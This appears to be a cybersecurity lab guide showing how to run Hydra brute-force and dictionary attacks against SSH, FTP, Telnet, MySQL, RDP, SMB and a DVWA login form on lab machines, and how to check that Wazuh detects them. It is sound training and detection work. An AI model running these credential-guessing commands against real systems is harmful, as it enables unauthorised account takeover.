# 🔑 Hydra — Password Cracking Lab

Guide to using Hydra for brute force and dictionary attacks in the cybersecurity lab.

---

## Overview

| Property | Value |
|---|---|
| **Tool** | THC Hydra |
| **Category** | Password Cracker / Brute Force |
| **Installed On** | Kali Linux |
| **Targets** | Metasploitable 2, Windows Server, DVWA |

---

## Basic Syntax

```bash
hydra -l <username> -P <wordlist> <target> <service>
```

| Flag | Description |
|---|---|
| `-l` | Single username |
| `-L` | Username list file |
| `-p` | Single password |
| `-P` | Password list file |
| `-t` | Number of parallel threads (default: 16) |
| `-vV` | Verbose output |
| `-f` | Stop on first match |
| `-s` | Custom port |

---

## Wordlists

Kali Linux includes built-in wordlists:

| Wordlist | Path | Size |
|---|---|---|
| rockyou.txt | `/usr/share/wordlists/rockyou.txt` | 14 million passwords |
| SecLists | `/usr/share/seclists/` | Various lists |
| Default credentials | `/usr/share/wordlists/` | Multiple files |

> **Note:** `rockyou.txt` may need to be decompressed first:
> ```bash
> sudo gunzip /usr/share/wordlists/rockyou.txt.gz
> ```

---

## Lab Exercises

### SSH Brute Force — Metasploitable 2

```bash
hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt \
  192.168.100.40 ssh -t 4 -vV -f
```

> **Expected result:** Password `msfadmin` found quickly since it's in most wordlists.

### FTP Brute Force — Metasploitable 2

```bash
hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt \
  192.168.100.40 ftp -t 4 -vV -f
```

### Telnet Brute Force — Metasploitable 2

```bash
hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt \
  192.168.100.40 telnet -t 4 -vV -f
```

### MySQL Brute Force — Metasploitable 2

```bash
hydra -l root -P /usr/share/wordlists/rockyou.txt \
  192.168.100.40 mysql -t 4 -vV -f
```

### RDP Brute Force — Windows Server

```bash
hydra -l Administrator -P /usr/share/wordlists/rockyou.txt \
  192.168.100.30 rdp -t 4 -vV -f
```

> ⚠️ **Warning:** RDP brute force is slow and may trigger account lockouts. Use a small wordlist for testing.

### SMB Brute Force — Windows Server

```bash
hydra -l Administrator -P /usr/share/wordlists/rockyou.txt \
  192.168.100.30 smb -t 4 -vV -f
```

### HTTP Form Brute Force — DVWA

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt \
  localhost -s 8080 http-get-form \
  "/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: PHPSESSID=<SESSION_ID>; security=low"
```

> Replace `<SESSION_ID>` with your actual DVWA session cookie.

---

## Using Username Lists

For attacks where you don't know the username:

```bash
# Create a small username list
echo -e "admin\nroot\nmsfadmin\nuser\ntest" > usernames.txt

# Brute force with both lists
hydra -L usernames.txt -P /usr/share/wordlists/rockyou.txt \
  192.168.100.40 ssh -t 4 -vV -f
```

---

## Supported Protocols

| Protocol | Service | Common Port |
|---|---|---|
| `ssh` | SSH | 22 |
| `ftp` | FTP | 21 |
| `telnet` | Telnet | 23 |
| `rdp` | Remote Desktop | 3389 |
| `smb` | SMB/CIFS | 445 |
| `mysql` | MySQL | 3306 |
| `postgres` | PostgreSQL | 5432 |
| `vnc` | VNC | 5900 |
| `http-get-form` | HTTP Forms | 80/8080 |
| `http-post-form` | HTTP POST Forms | 80/8080 |
| `smtp` | SMTP | 25 |

---

## Wazuh Detection

Hydra attacks should generate alerts in Wazuh:

1. Run a brute force attack against Windows Server
2. Check the Wazuh Dashboard:
   - **Security Events** → Filter by agent
   - Look for **multiple failed authentication** alerts
   - Verify MITRE ATT&CK mapping to **T1110 (Brute Force)**

---

## Best Practices for Lab Testing

- Start with **small wordlists** to verify the attack works
- Use `-t 4` (4 threads) to avoid overwhelming targets
- Use `-f` to stop on first valid credential
- Monitor target VM performance during attacks
- Check Wazuh for generated alerts after each test

---

[← Nmap](Nmap.md) · [Next: Burp Suite →](BurpSuite.md)
